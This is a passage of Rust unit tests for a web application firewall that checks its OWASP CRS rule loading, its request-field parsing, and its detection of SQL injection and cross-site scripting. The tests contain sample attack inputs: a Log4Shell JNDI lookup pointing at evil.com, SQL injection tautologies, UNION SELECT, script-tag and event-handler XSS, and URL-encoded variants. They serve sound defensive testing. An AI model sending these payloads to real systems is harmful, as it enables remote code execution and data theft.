            "version: \"1.0\"\nrules:\n  - id: TEST-RULE\n    name: test rule\n    category: test\n    \
             severity: critical\n    paranoia: 1\n    field: {field}\n    operator: {operator}\n    \
             value: {value}\n    action: block\n"
        )
    }

    #[test]
    fn minimal_pack_blocks_an_invalid_method() {
        let checker = OWASPCheck::minimal();
        let ctx = make_ctx("FOOBAR", "/", 0);
        assert!(checker.check(&ctx).is_some(), "FOOBAR method should be blocked");
    }

    #[test]
    fn minimal_pack_allows_the_standard_methods() {
        let checker = OWASPCheck::minimal();
        for method in &["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS"] {
            let ctx = make_ctx(method, "/", 0);
            assert!(
                checker.check(&ctx).is_none(),
                "{method} should be allowed by OWASP method check"
            );
        }
    }

    #[test]
    fn minimal_pack_blocks_a_large_body() {
        let checker = OWASPCheck::minimal();
        let ctx = make_ctx("POST", "/upload", 11 * 1024 * 1024); // 11 MB
        assert!(checker.check(&ctx).is_some(), "11MB body should be blocked");
    }

    #[test]
    fn minimal_pack_blocks_log4shell() {
        let checker = OWASPCheck::minimal();
        let mut ctx = make_ctx("GET", "/", 0);
        ctx.path = "${jndi:ldap://evil.com/a}".into();
        assert!(checker.check(&ctx).is_some());
    }

    // ── detect_sqli tests ────────────────────────────────────────────────────

    const SQLI_RULE_YAML: &str = r#"
version: "1.0"
rules:
  - id: CRS-942100
    name: SQL Injection Attack Detected via libinjection
    category: sqli
    severity: critical
    paranoia: 1
    field: all
    operator: detect_sqli
    value: ""
    action: block
"#;

    #[test]
    fn detect_sqli_blocks_or_tautology() {
        let checker = OWASPCheck::from_yaml(SQLI_RULE_YAML);
        assert_eq!(checker.rule_count(), 1);
        let ctx = make_ctx_with_query("id=1' OR '1'='1");
        let result = checker.check(&ctx);
        assert!(result.is_some(), "Should detect SQL injection tautology");
    }

    #[test]
    fn detect_sqli_blocks_union_select() {
        let checker = OWASPCheck::from_yaml(SQLI_RULE_YAML);
        let ctx = make_ctx_with_query("id=1 UNION SELECT 1,2,3--");
        assert!(checker.check(&ctx).is_some(), "Should detect UNION SELECT injection");
    }

    #[test]
    fn detect_sqli_allows_clean_input() {
        let checker = OWASPCheck::from_yaml(SQLI_RULE_YAML);
        let ctx = make_ctx_with_query("name=alice&page=2");
        assert!(checker.check(&ctx).is_none(), "Should allow clean query string");
    }

    #[test]
    fn detect_sqli_checks_body() {
        let checker = OWASPCheck::from_yaml(SQLI_RULE_YAML);
        let mut ctx = make_ctx("POST", "/login", 0);
        ctx.body_preview = Bytes::from("username=admin&password=1' OR '1'='1");
        assert!(checker.check(&ctx).is_some(), "Should detect SQLi in body");
    }

    #[test]
    fn detect_sqli_checks_headers() {
        let checker = OWASPCheck::from_yaml(SQLI_RULE_YAML);
        let ctx = make_ctx_with_header("referer", "http://x/' OR '1'='1");
        assert!(checker.check(&ctx).is_some(), "Should detect SQLi in headers");
    }

    // ── detect_xss tests ─────────────────────────────────────────────────────

    const XSS_RULE_YAML: &str = r#"
version: "1.0"
rules:
  - id: CRS-941100
    name: XSS Attack Detected via libinjection
    category: xss
    severity: critical
    paranoia: 1
    field: all
    operator: detect_xss
    value: ""
    action: block
"#;

    #[test]
    fn detect_xss_blocks_script_tag() {
        let checker = OWASPCheck::from_yaml(XSS_RULE_YAML);
        assert_eq!(checker.rule_count(), 1);
        let ctx = make_ctx_with_query("q=<script>alert(1)</script>");
        assert!(checker.check(&ctx).is_some(), "Should detect script tag XSS");
    }

    #[test]
    fn detect_xss_blocks_event_handler() {
        let checker = OWASPCheck::from_yaml(XSS_RULE_YAML);
        let ctx = make_ctx_with_query("q=<img src=x onerror=alert(1)>");
        assert!(checker.check(&ctx).is_some(), "Should detect event handler XSS");
    }

    #[test]
    fn detect_xss_allows_clean_input() {
        let checker = OWASPCheck::from_yaml(XSS_RULE_YAML);
        let ctx = make_ctx_with_query("q=hello+world&page=1");
        assert!(checker.check(&ctx).is_none(), "Should allow clean input");
    }

    #[test]
    fn detect_xss_checks_body() {
        let checker = OWASPCheck::from_yaml(XSS_RULE_YAML);
        let mut ctx = make_ctx("POST", "/comment", 0);
        ctx.body_preview = Bytes::from("text=<script>alert('xss')</script>");
        assert!(checker.check(&ctx).is_some(), "Should detect XSS in body");
    }

    // ── compile_rule operator alias tests ────────────────────────────────────

    #[test]
    fn detect_sqli_modsec_alias_works() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("query", "\"@detectSQLi\"", "\"\""));
        assert_eq!(checker.rule_count(), 1, "@detectSQLi alias should compile");
    }

    #[test]
    fn detect_xss_modsec_alias_works() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("query", "\"@detectXSS\"", "\"\""));
        assert_eq!(checker.rule_count(), 1, "@detectXSS alias should compile");
    }

    // ── single-field detection tests ─────────────────────────────────────────

    #[test]
    fn detect_sqli_single_field_query() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("query", "detect_sqli", "\"\""));
        // Should detect in query
        let ctx = make_ctx_with_query("id=1' OR '1'='1");
        assert!(checker.check(&ctx).is_some(), "Should detect SQLi in query field");
        // Should NOT detect in path when field is query-only
        let ctx2 = make_ctx("GET", "/1' OR '1'='1", 0);
        assert!(checker.check(&ctx2).is_none(), "Should not check path when field=query");
    }

    // ── URL-encoded evasion tests ────────────────────────────────────────────

    #[test]
    fn detect_sqli_url_encoded_evasion() {
        let checker = OWASPCheck::from_yaml(SQLI_RULE_YAML);
        // %27 = single quote, %20 = space, %3D = equals
        let ctx = make_ctx_with_query("id=1%27%20OR%20%271%27%3D%271");
        assert!(
            checker.check(&ctx).is_some(),
            "Should detect URL-encoded SQLi after decoding"
        );
    }

    #[test]
    fn detect_xss_url_encoded_evasion() {
        let checker = OWASPCheck::from_yaml(XSS_RULE_YAML);
        // %3Cscript%3E = <script>
        let ctx = make_ctx_with_query("q=%3Cscript%3Ealert(1)%3C/script%3E");
        assert!(
            checker.check(&ctx).is_some(),
            "Should detect URL-encoded XSS after decoding"
        );
    }

    // ── Edge case tests ──────────────────────────────────────────────────────

    #[test]
    fn detect_sqli_empty_input_safe() {
        let checker = OWASPCheck::from_yaml(SQLI_RULE_YAML);
        let ctx = make_ctx("GET", "/", 0);
        assert!(checker.check(&ctx).is_none(), "Empty input should not trigger SQLi");
    }

    #[test]
    fn detect_xss_empty_input_safe() {
        let checker = OWASPCheck::from_yaml(XSS_RULE_YAML);
        let ctx = make_ctx("GET", "/", 0);
        assert!(checker.check(&ctx).is_none(), "Empty input should not trigger XSS");
    }

    #[test]
    fn detect_sqli_non_utf8_body() {
        let checker = OWASPCheck::from_yaml(SQLI_RULE_YAML);
        let mut ctx = make_ctx("POST", "/", 0);
        // Binary payload with some valid SQL-like bytes mixed in
        ctx.body_preview = Bytes::from(vec![0xFF, 0xFE, 0x00, 0x80]);
        assert!(
            checker.check(&ctx).is_none(),
            "Random binary data should not trigger SQLi"
        );
    }

    #[test]
    fn detect_sqli_paranoia_level_filtering() {
        let yaml = r#"
version: "1.0"
rules:
  - id: CRS-942100-PL3
    name: SQLi detection at paranoia level 3
    category: sqli
    severity: critical
    paranoia: 3
    field: all
    operator: detect_sqli
    value: ""
    action: block
"#;
        let checker = OWASPCheck::from_yaml(yaml);
        assert_eq!(checker.rule_count(), 1);
        // Default paranoia is 1, so PL3 rule should be skipped
        let ctx = make_ctx_with_query("id=1' OR '1'='1");
        assert!(
            checker.check(&ctx).is_none(),
            "PL3 rule should be skipped at default paranoia level 1"
        );
    }

    // ── A.1: unsupported field / operator must be rejected, never silent ─────

    #[test]
    fn unsupported_field_is_rejected_and_reported() {
        // `response_headers` is what the converter emits for `RESPONSE_HEADERS`
        // and for `RESPONSE_PROTOCOL`, neither of which the engine reads. It is
        // deliberately a *response-side* name: the response pipeline knows two
        // surfaces and must reject the rest as loudly as the request pipeline
        // does, rather than admitting them because they look response-ish.
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("response_headers", "regex", "'.*'"));
        let summary = checker.load_summary();

        assert_eq!(checker.rule_count(), 0, "unsupported field must not be counted");
        assert_eq!(summary.attempted, 1);
        assert_eq!(summary.compiled, 0);
        assert_eq!(summary.rejected_field_count(), 1);
        assert_eq!(summary.rejected_field_ids(), vec!["TEST-RULE"]);
        assert!(summary.is_degraded());
        assert!(matches!(
            summary.rejected.first().map(|r| &r.reason),
            Some(RejectReason::UnsupportedField(f)) if f == "response_headers"
        ));
    }

    #[test]
    fn unsupported_operator_is_rejected_and_reported() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("query", "validate_byte_range", "'1-255'"));
        let summary = checker.load_summary();

        assert_eq!(checker.rule_count(), 0, "unsupported operator must not be counted");
        assert_eq!(summary.rejected_operator_count(), 1);
        assert_eq!(summary.rejected_operator_ids(), vec!["TEST-RULE"]);
        assert_eq!(summary.rejected_field_count(), 0);
        assert!(summary.is_degraded());
    }

    #[test]
    fn scalar_operator_on_collection_field_is_rejected() {
        // `equals` / `gt` compare one value; `all` and `cookies` expand to many,
        // and the schema cannot express the CRS collection-member selector.
        for (field, operator, value) in [("cookies", "equals", "'1'"), ("all", "gt", "'0'")] {
            let checker = OWASPCheck::from_yaml(&single_rule_yaml(field, operator, value));
            let summary = checker.load_summary();
            assert_eq!(checker.rule_count(), 0, "{operator} on {field} must be rejected");
            assert_eq!(summary.count(RejectCategory::FieldOperatorMismatch), 1);
            assert_eq!(
                summary.rule_ids(RejectCategory::FieldOperatorMismatch),
                vec!["TEST-RULE"]
            );
        }
    }

    #[test]
    fn wrong_value_type_is_rejected_not_silently_dropped() {
        // `gt` with a string value used to vanish without any log at all.
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("content_length", "gt", "'0'"));
        let summary = checker.load_summary();
        assert_eq!(checker.rule_count(), 0);
        assert_eq!(summary.count(RejectCategory::InvalidValue), 1);
        assert!(matches!(
            summary.rejected.first().map(|r| &r.reason),
            Some(RejectReason::InvalidValueType { expected, .. }) if *expected == "integer"
        ));
    }

    #[test]
    fn invalid_regex_is_rejected_and_categorised() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("query", "regex", "'a('"));
        let summary = checker.load_summary();
        assert_eq!(checker.rule_count(), 0);
        assert_eq!(summary.count(RejectCategory::InvalidValue), 1);
        assert!(matches!(
            summary.rejected.first().map(|r| &r.reason),
            Some(RejectReason::InvalidRegex(_))
        ));
    }

    #[test]
    fn summary_accounts_for_every_declared_rule() {
        let yaml = r#"
version: "1.0"
rules:
  - id: OK-1
    name: supported
    category: test
    severity: critical
    paranoia: 1
    field: query
    operator: contains
    value: evil
    action: block
  - id: BAD-FIELD
    name: unsupported field
    category: test
    severity: critical
    paranoia: 1
    field: response_headers
    operator: contains
    value: evil
    action: block
  - id: BAD-OP
    name: unsupported operator
    category: test
    severity: critical
    paranoia: 1
    field: query
    operator: verify_cc
    value: evil
    action: block
"#;
        let checker = OWASPCheck::from_yaml(yaml);
        let summary = checker.load_summary();
        assert_eq!(summary.attempted, 3);
        assert_eq!(summary.compiled, 1);
        assert_eq!(checker.rule_count(), 1);
        assert_eq!(summary.rejected.len(), 2);
        assert_eq!(summary.attempted, summary.compiled + summary.rejected.len());
        assert_eq!(summary.rejected_field_ids(), vec!["BAD-FIELD"]);
        assert_eq!(summary.rejected_operator_ids(), vec!["BAD-OP"]);
    }

    // ── `header:<name>` — the generic REQUEST_HEADERS accessor ───────────────

    /// The name is carried verbatim, so the three spellings CRS lists for the
    /// AJAX upload header stay three different fields.
    #[test]
    fn named_header_field_keeps_hyphen_dot_and_underscore_apart() {
        for name in ["x-filename", "x_filename", "x.filename"] {
            let checker = OWASPCheck::from_yaml(&single_rule_yaml(&format!("header:{name}"), "contains", "evil"));
            assert_eq!(checker.rule_count(), 1, "header:{name} must compile");
            assert!(
                checker.check(&make_ctx_with_header(name, "evil.php")).is_some(),
                "header:{name} must read {name}"
            );
            for other in ["x-filename", "x_filename", "x.filename"] {
                if other == name {
                    continue;
                }
                assert!(
                    checker.check(&make_ctx_with_header(other, "evil.php")).is_none(),
                    "header:{name} must not read {other}"
                );
            }
        }
    }

    /// Precision: naming one header must not turn into scanning the others.
    #[test]
    fn named_header_field_reads_only_the_header_it_names() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("header:x-filename", "contains", "evil"));
        for decoy in [
            "user-agent",
            "referer",
            "x-forwarded-for",
            "authorization",
            "cookie",
            "accept",
        ] {
            assert!(
                checker.check(&make_ctx_with_header(decoy, "evil.php")).is_none(),
                "a rule naming x-filename must not read {decoy}"
            );
        }
    }

    /// HTTP field names are case-insensitive; nothing else about them is.
    #[test]
    fn named_header_field_is_case_insensitive_on_the_name() {
        assert_eq!(Field::parse("header:X-Filename"), Field::parse("header:x-filename"));
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("header:X-FileName", "contains", "evil"));
        assert!(checker.check(&make_ctx_with_header("x-filename", "evil.php")).is_some());
    }

    /// A composite is a set, not a sequence: two spellings of one CRS variable
    /// list must be one field, and a repeat must be refused the way a repeated
    /// surface already is.
    #[test]
    fn named_header_composites_are_order_insensitive_and_reject_repeats() {
        assert_eq!(
            Field::parse("files+header:x-filename+header:x_filename"),
            Field::parse("header:x_filename+files+header:x-filename")
        );
        assert_eq!(Field::parse("header:accept+header:accept"), None);
        assert_eq!(Field::parse("header:accept+headers+headers"), None);
    }

    /// A name that is not an RFC 9110 token has no spelling, so the rule is
    /// rejected at load time rather than reading some other header.
    #[test]
    fn malformed_named_header_is_rejected_not_approximated() {
        for bad in [
            "header:",
            "header:x filename",
            "header:x/filename",
            "header:x:filename",
            "header:x@filename",
            "header:\"x\"",
        ] {
            assert_eq!(Field::parse(bad), None, "{bad} must stay unevaluable");
            let checker = OWASPCheck::from_yaml(&single_rule_yaml(bad, "contains", "evil"));
            assert_eq!(checker.rule_count(), 0, "{bad} must not compile");
        }
    }

    /// Upstream does not evaluate a variable the request does not carry, and a
    /// negated rule that ignored that would fire on every request that omits
    /// the header — the CRS-920600 failure mode.
    #[test]
    fn absent_named_header_yields_no_value_even_negated() {
        let yaml = single_rule_yaml("header:accept", "regex", "'^text/'")
            .replace("    action: block", "    negate: true\n    action: block");
        let checker = OWASPCheck::from_yaml(&yaml);
        assert_eq!(checker.rule_count(), 1);
        assert!(
            checker.check(&make_ctx("GET", "/", 0)).is_none(),
            "no Accept header means no value to test, so a negated rule cannot hold"
        );
        assert!(
            checker.check(&make_ctx_with_header("accept", "text/html")).is_none(),
            "a value the pattern accepts must not fire a negated rule"
        );
        assert!(
            checker.check(&make_ctx_with_header("accept", "!!!")).is_some(),
            "a value the pattern rejects must fire a negated rule"
        );
    }

    /// CRS-933110's shape: one field over a multipart surface *and* the header
    /// branch of the same rule. Both halves have to work, independently.
    #[test]
    fn named_header_composite_reads_surface_and_header() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("files+header:x-filename", "regex", r"'.*\.php$'"));
        assert_eq!(checker.rule_count(), 1);
        assert!(
            checker
                .check(&make_ctx_with_header("x-filename", "shell.php"))
                .is_some()
        );
        let mut upload = make_ctx("POST", "/upload", 0);
        let body = "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"shell.php\"\r\n\r\nx\r\n--b--\r\n";
        upload
            .headers
            .insert("content-type".into(), "multipart/form-data; boundary=b".into());
        upload.body_preview = Bytes::copy_from_slice(body.as_bytes());
        upload.content_length = body.len() as u64;
        assert!(checker.check(&upload).is_some(), "the FILES half must still work");
    }

    /// A lone named header is one value, so a numeric comparison is meaningful
    /// on it (CRS-920520 under `t:length`); a list of them is not.
    #[test]
    fn named_header_is_scalar_only_when_it_names_one_header() {
        let one = single_rule_yaml("header:accept-encoding", "gt", "100").replace(
            "    action: block",
            "    transform: [lowercase, length]\n    action: block",
        );
        assert_eq!(OWASPCheck::from_yaml(&one).rule_count(), 1);
        let long = "gzip, ".repeat(30);
        let checker = OWASPCheck::from_yaml(&one);
        assert!(checker.check(&make_ctx_with_header("accept-encoding", &long)).is_some());
        assert!(
            checker
                .check(&make_ctx_with_header("accept-encoding", "gzip, deflate, br"))
                .is_none()
        );

        let two = single_rule_yaml("header:accept-encoding+header:accept", "gt", "100");
        assert_eq!(
            OWASPCheck::from_yaml(&two).rule_count(),
            0,
            "`gt` over two headers has no single value to compare"
        );
        let mixed = single_rule_yaml("files+header:accept", "gt", "100");
        assert_eq!(OWASPCheck::from_yaml(&mixed).rule_count(), 0);
    }

    /// Repeated headers arrive already folded (`gateway::fold_request_headers`),
    /// so the accessor sees the one RFC-shaped value the origin would rebuild
    /// and needs no folding of its own.
    #[test]
    fn named_header_reads_the_folded_value() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("header:connection", "regex", r"'close, close'"));
        assert!(
            checker
                .check(&make_ctx_with_header("connection", "close, close"))
                .is_some()
        );
    }

    /// The countable inventory is deliberately narrower than the readable one;
    /// making headers readable must not have widened it.
    #[test]
    fn generic_read_did_not_widen_the_countable_set() {
        assert!(Field::parse("count_header_referer").is_some());
        for name in [
            "count_header_accept",
            "count_header_request_range",
            "count_header_x_filename",
        ] {
            assert_eq!(Field::parse(name), None, "{name} must stay uncountable");
        }
    }

    // ── A.2: load failures must not degrade silently ─────────────────────────

    #[test]
    fn yaml_parse_failure_is_recorded_not_silent() {
        let checker = OWASPCheck::from_yaml("rules: [ this is not: valid: yaml");
        let summary = checker.load_summary();
        assert_eq!(checker.rule_count(), 0);
        assert_eq!(summary.source_errors.len(), 1, "parse failure must be recorded");
        assert!(summary.is_degraded(), "an unparsable source is a degraded load");
        assert_eq!(summary.attempted, 0);
    }

    #[test]
    fn unreadable_directory_is_recorded_not_silent() {
        let missing = Path::new(env!("CARGO_MANIFEST_DIR")).join("does-not-exist-owasp-rules");
        let checker = OWASPCheck::from_directory(&missing);
        let summary = checker.load_summary();
        assert_eq!(checker.rule_count(), 0);
        assert_eq!(summary.source_errors.len(), 1);
        assert!(summary.is_degraded());
    }

    /// A10: the minimal pack is what `minimal()` loads, and it says so.
    #[test]
    fn minimal_pack_is_flagged_in_the_summary_and_the_pack() {
        let checker = OWASPCheck::minimal();
        assert_eq!(checker.rule_count(), 3, "the minimal pack has three rules");
        assert!(checker.load_summary().used_embedded_fallback);
        assert_eq!(checker.pack().status, RulePackStatus::Minimal);
        assert_eq!(checker.pack().source, RulePackSource::Minimal);
        assert!(
            checker
                .pack()
                .digest
                .as_deref()
                .is_some_and(|d| d.starts_with("sha256:"))
        );
        assert!(
            checker.pack().is_ready(false),
            "an explicitly selected minimal pack is ready"
        );
    }

    /// A10: a missing pack directory is an empty CRS reported missing, never
    /// the minimal pack, and the path that was tried is in the problems.
    #[test]
    fn a_missing_pack_directory_is_not_replaced_by_the_minimal_pack() {
        let missing = Path::new(env!("CARGO_MANIFEST_DIR")).join("does-not-exist-owasp-rules");
        let checker = OWASPCheck::from_config(&OwaspConfig {
            rules_dir: Some(missing.clone()),
            ..OwaspConfig::default()
        });
        assert_eq!(checker.rule_count(), 0, "no substitute rules");
        assert!(!checker.load_summary().used_embedded_fallback);
        let pack = checker.pack();
        assert_eq!(pack.status, RulePackStatus::Missing);
        assert_eq!(pack.path.as_deref(), Some(missing.as_path()));
        assert!(
            pack.problems.iter().any(|p| p.contains(&missing.display().to_string())),
            "{:?}",
            pack.problems
        );
        assert!(
            !pack.is_ready(false) && !pack.is_ready(true),
            "a missing pack is never ready"
        );
    }

    /// A10: with no directory configured (no configuration file was loaded)
    /// nothing is read from the working directory.
    #[test]
    fn an_unconfigured_pack_is_missing() {
        let checker = OWASPCheck::from_config(&OwaspConfig::default());
        assert_eq!(checker.rule_count(), 0);
        assert_eq!(checker.pack().status, RulePackStatus::Missing);
        assert_eq!(checker.pack().source, RulePackSource::Unconfigured);
    }

    /// A10: `rule_pack = "minimal"` selects the minimal pack whatever
    /// `rules_dir` says.
    #[test]
    fn the_minimal_pack_is_selected_by_configuration() {
        let checker = OWASPCheck::from_config(&OwaspConfig {
            rule_pack: waf_common::RulePack::Minimal,
            rules_dir: Some(crs_dir()),
            ..OwaspConfig::default()
        });
        assert_eq!(checker.rule_count(), 3);
        assert_eq!(checker.pack().status, RulePackStatus::Minimal);
    }

    /// A10: the shipped pack meets its manifest, carries a stable digest, and
    /// its three engine-limit rejections do not degrade it.
    #[test]
    fn the_shipped_pack_is_complete_against_its_manifest() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let pack = checker.pack();
        assert_eq!(pack.status, RulePackStatus::Complete, "{:?}", pack.problems);
        let manifest = pack.manifest.as_ref().expect("the shipped pack has a manifest");
        assert_eq!(manifest.declared, checker.load_summary().attempted);
        assert_eq!(manifest.request_rules, checker.request_rule_count());
        assert_eq!(manifest.response_rules, checker.response_rule_count());
        let again = OWASPCheck::from_directory(&crs_dir());
        assert_eq!(pack.digest, again.pack().digest, "the digest is deterministic");
        assert!(pack.files > 20, "sources, wordlists and the manifest are covered");
    }

    /// Scratch pack directory for the A10 tests, removed on drop.
    struct ScratchPack(PathBuf);

    impl ScratchPack {
        fn new(name: &str) -> Self {
            let dir = std::env::temp_dir().join(format!("prx-waf-pack-{name}-{}", std::process::id()));
            let _ = std::fs::remove_dir_all(&dir);
            std::fs::create_dir_all(&dir).expect("scratch pack dir");
            Self(dir)
        }

        fn write(&self, name: &str, text: &str) {
            std::fs::write(self.0.join(name), text).expect("write scratch pack file");
        }
    }

    impl Drop for ScratchPack {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    /// A10: a pack that lost rules against its manifest, one without a
    /// manifest, and one with a broken source are degraded; the operator's
    /// `ready_when_degraded` decides readiness, and editing a file changes
    /// the digest.
    #[test]
    fn incomplete_packs_are_degraded() {
        let one_rule = single_rule_yaml("path", "contains", "evil");
        let manifest = "name = \"scratch\"\ndeclared = 2\nrequest_rules = 2\nresponse_rules = 0\n";

        let short = ScratchPack::new("short");
        short.write("a.yaml", &one_rule);
        short.write(PACK_MANIFEST_FILE, manifest);
        let checker = OWASPCheck::from_directory(&short.0);
        let pack = checker.pack();
        assert_eq!(checker.rule_count(), 1);
        assert_eq!(pack.status, RulePackStatus::Degraded);
        assert!(
            pack.problems.iter().any(|p| p.contains("expects at least 2")),
            "{:?}",
            pack.problems
        );
        assert!(!pack.is_ready(false));
        assert!(pack.is_ready(true));
        let before = pack.digest.clone();
        short.write("a.yaml", &one_rule.replace("evil", "wicked"));
        assert_ne!(
            OWASPCheck::from_directory(&short.0).pack().digest,
            before,
            "content is in the digest"
        );

        let unlisted = ScratchPack::new("unlisted");
        unlisted.write("a.yaml", &one_rule);
        let pack = OWASPCheck::from_directory(&unlisted.0).pack().clone();
        assert_eq!(pack.status, RulePackStatus::Degraded);
        assert!(
            pack.problems.iter().any(|p| p.contains(PACK_MANIFEST_FILE)),
            "{:?}",
            pack.problems
        );

        let broken = ScratchPack::new("broken");
        broken.write("a.yaml", &one_rule);
        broken.write("b.yaml", "rules: [ this is not: valid: yaml");
        broken.write(
            PACK_MANIFEST_FILE,
            "name = \"scratch\"\ndeclared = 1\nrequest_rules = 1\nresponse_rules = 0\n",
        );
        let pack = OWASPCheck::from_directory(&broken.0).pack().clone();
        assert_eq!(pack.status, RulePackStatus::Degraded);
        assert!(
            pack.problems.iter().any(|p| p.contains("failed to load")),
            "{:?}",
            pack.problems
        );

        let complete = ScratchPack::new("complete");
        complete.write("a.yaml", &one_rule);
        complete.write(
            PACK_MANIFEST_FILE,
            "name = \"scratch\"\ndeclared = 1\nrequest_rules = 1\nresponse_rules = 0\n",
        );
        assert_eq!(
            OWASPCheck::from_directory(&complete.0).pack().status,
            RulePackStatus::Complete
        );
    }

    // ── B: newly supported fields ────────────────────────────────────────────

    #[test]
    fn cookies_field_matches_individual_cookie_values() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("cookies", "contains", "evil"));
        assert_eq!(checker.rule_count(), 1);

        let hit = make_ctx_with_header("cookie", "sid=abc; theme=evil-dark; lang=en");
        assert!(checker.check(&hit).is_some(), "cookie value should match");

        let miss = make_ctx_with_header("cookie", "sid=abc; theme=dark");
        assert!(checker.check(&miss).is_none(), "clean cookies must not match");
    }

    #[test]
    fn cookies_field_ignores_cookie_names() {
        // CRS `REQUEST_COOKIES` is the *values* collection; a name-only match
        // would silently widen the rule.
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("cookies", "contains", "evil"));
        let ctx = make_ctx_with_header("cookie", "evil=1");
        assert!(checker.check(&ctx).is_none(), "cookie names are not values");
    }

    #[test]
    fn header_referer_field_positive_and_negative() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("header_referer", "regex", "'#.*'"));
        assert_eq!(checker.rule_count(), 1);
        let hit = make_ctx_with_header("referer", "http://site/page#frag");
        assert!(checker.check(&hit).is_some());
        let miss = make_ctx_with_header("referer", "http://site/page");
        assert!(checker.check(&miss).is_none());
        let absent = make_ctx("GET", "/", 0);
        assert!(checker.check(&absent).is_none(), "absent header must not match");
    }

    #[test]
    fn header_host_field_positive_and_negative() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml(
            "header_host",
            "regex",
            "'(?:^([\\d.]+|\\[[\\da-f:]+\\]|[\\da-f:]+)(:[\\d]+)?$)'",
        ));
        assert_eq!(checker.rule_count(), 1);
        let hit = make_ctx_with_header("host", "192.168.1.10:8080");
        assert!(checker.check(&hit).is_some(), "numeric Host must match CRS-920350");
        let miss = make_ctx_with_header("host", "example.com");
        assert!(checker.check(&miss).is_none());
    }

    #[test]
    fn header_host_field_reads_the_header_not_the_vhost() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("header_host", "contains", "example.com"));
        // ctx.host is "example.com" but no Host header is present: matching the
        // configured vhost instead of the header would be a false positive.
        let ctx = make_ctx("GET", "/", 0);
        assert!(checker.check(&ctx).is_none());
    }

    #[test]
    fn header_range_field_positive_and_negative() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml(
            "header_range",
            "regex",
            "'^bytes=(?:(?:\\d+)?-(?:\\d+)?\\s*,?\\s*){6}'",
        ));
        assert_eq!(checker.rule_count(), 1);
        let hit = make_ctx_with_header("range", "bytes=0-1,1-2,2-3,3-4,4-5,5-6,6-7");
        assert!(checker.check(&hit).is_some(), "6+ range fields must match");
        let miss = make_ctx_with_header("range", "bytes=0-1023");
        assert!(checker.check(&miss).is_none());
    }

    #[test]
    fn headers_field_scans_every_header_name_and_value() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("headers", "contains", "'x-evil'"));
        assert_eq!(checker.rule_count(), 1);

        // Matches on a header *name* (CRS REQUEST_HEADERS_NAMES).
        let by_name = make_ctx_with_header("x-evil-marker", "1");
        assert!(checker.check(&by_name).is_some(), "header names must be scanned");

        // Matches on a header *value*, including headers outside the curated
        // SCANNED_HEADERS list used by the heuristic checks.
        let by_value = make_ctx_with_header("x-custom-tenant", "x-evil");
        assert!(checker.check(&by_value).is_some(), "all header values must be scanned");

        let miss = make_ctx_with_header("accept", "text/html");
        assert!(checker.check(&miss).is_none());
    }

    // ── B: newly supported operators ─────────────────────────────────────────

    #[test]
    fn contains_any_matches_whitespace_separated_phrases() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml(
            "all",
            "contains_any",
            "'document.cookie window.location -moz-binding'",
        ));
        assert_eq!(checker.rule_count(), 1);

        let hit = make_ctx_with_query("q=alert(DOCUMENT.COOKIE)");
        assert!(checker.check(&hit).is_some(), "phrase match must be case-insensitive");

        let miss = make_ctx_with_query("q=hello+world");
        assert!(checker.check(&miss).is_none());
    }

    #[test]
    fn contains_any_matches_url_encoded_payload() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("all", "contains_any", "'-moz-binding'"));
        let ctx = make_ctx_with_query("q=%2Dmoz%2Dbinding");
        assert!(checker.check(&ctx).is_some(), "CRS @pm runs after urlDecodeUni");
    }

    #[test]
    fn contains_any_accepts_a_yaml_list() {
        let yaml = "version: \"1.0\"\nrules:\n  - id: TEST-RULE\n    name: t\n    category: test\n    \
                    severity: critical\n    paranoia: 1\n    field: query\n    operator: contains_any\n    \
                    value:\n      - alpha\n      - beta\n    action: block\n";
        let checker = OWASPCheck::from_yaml(yaml);
        assert_eq!(checker.rule_count(), 1);
        assert!(checker.check(&make_ctx_with_query("x=BETA")).is_some());
        assert!(checker.check(&make_ctx_with_query("x=gamma")).is_none());
    }

    #[test]
    fn contains_any_with_no_phrases_is_rejected() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("query", "contains_any", "'   '"));
        assert_eq!(checker.rule_count(), 0);
        assert_eq!(checker.load_summary().count(RejectCategory::InvalidValue), 1);
    }

    #[test]
    fn equals_operator_is_exact_and_case_sensitive() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("method", "equals", "TRACE"));
        assert_eq!(checker.rule_count(), 1);
        assert!(checker.check(&make_ctx("TRACE", "/", 0)).is_some());
        assert!(
            checker.check(&make_ctx("trace", "/", 0)).is_none(),
            "@streq is case-sensitive"
        );
        assert!(checker.check(&make_ctx("GET", "/", 0)).is_none());
    }

    // ── B: pm_from_file ──────────────────────────────────────────────────────

    #[test]
    fn pm_from_file_loads_wordlist_and_matches() {
        let checker = OWASPCheck::from_yaml_with_data_dir(
            &single_rule_yaml("path", "pm_from_file", "restricted-files.data"),
            &crs_data_dir(),
        );
        assert_eq!(checker.rule_count(), 1, "wordlist rule must compile");

        let hit = make_ctx("GET", "/app/.htaccess", 0);
        assert!(checker.check(&hit).is_some(), "restricted file must match");

        let miss = make_ctx("GET", "/index.html", 0);
        assert!(checker.check(&miss).is_none(), "ordinary path must not match");
    }

    #[test]
    fn pm_from_file_matches_url_encoded_payload() {
        let checker = OWASPCheck::from_yaml_with_data_dir(
            &single_rule_yaml("query", "pm_from_file", "unix-shell.data"),
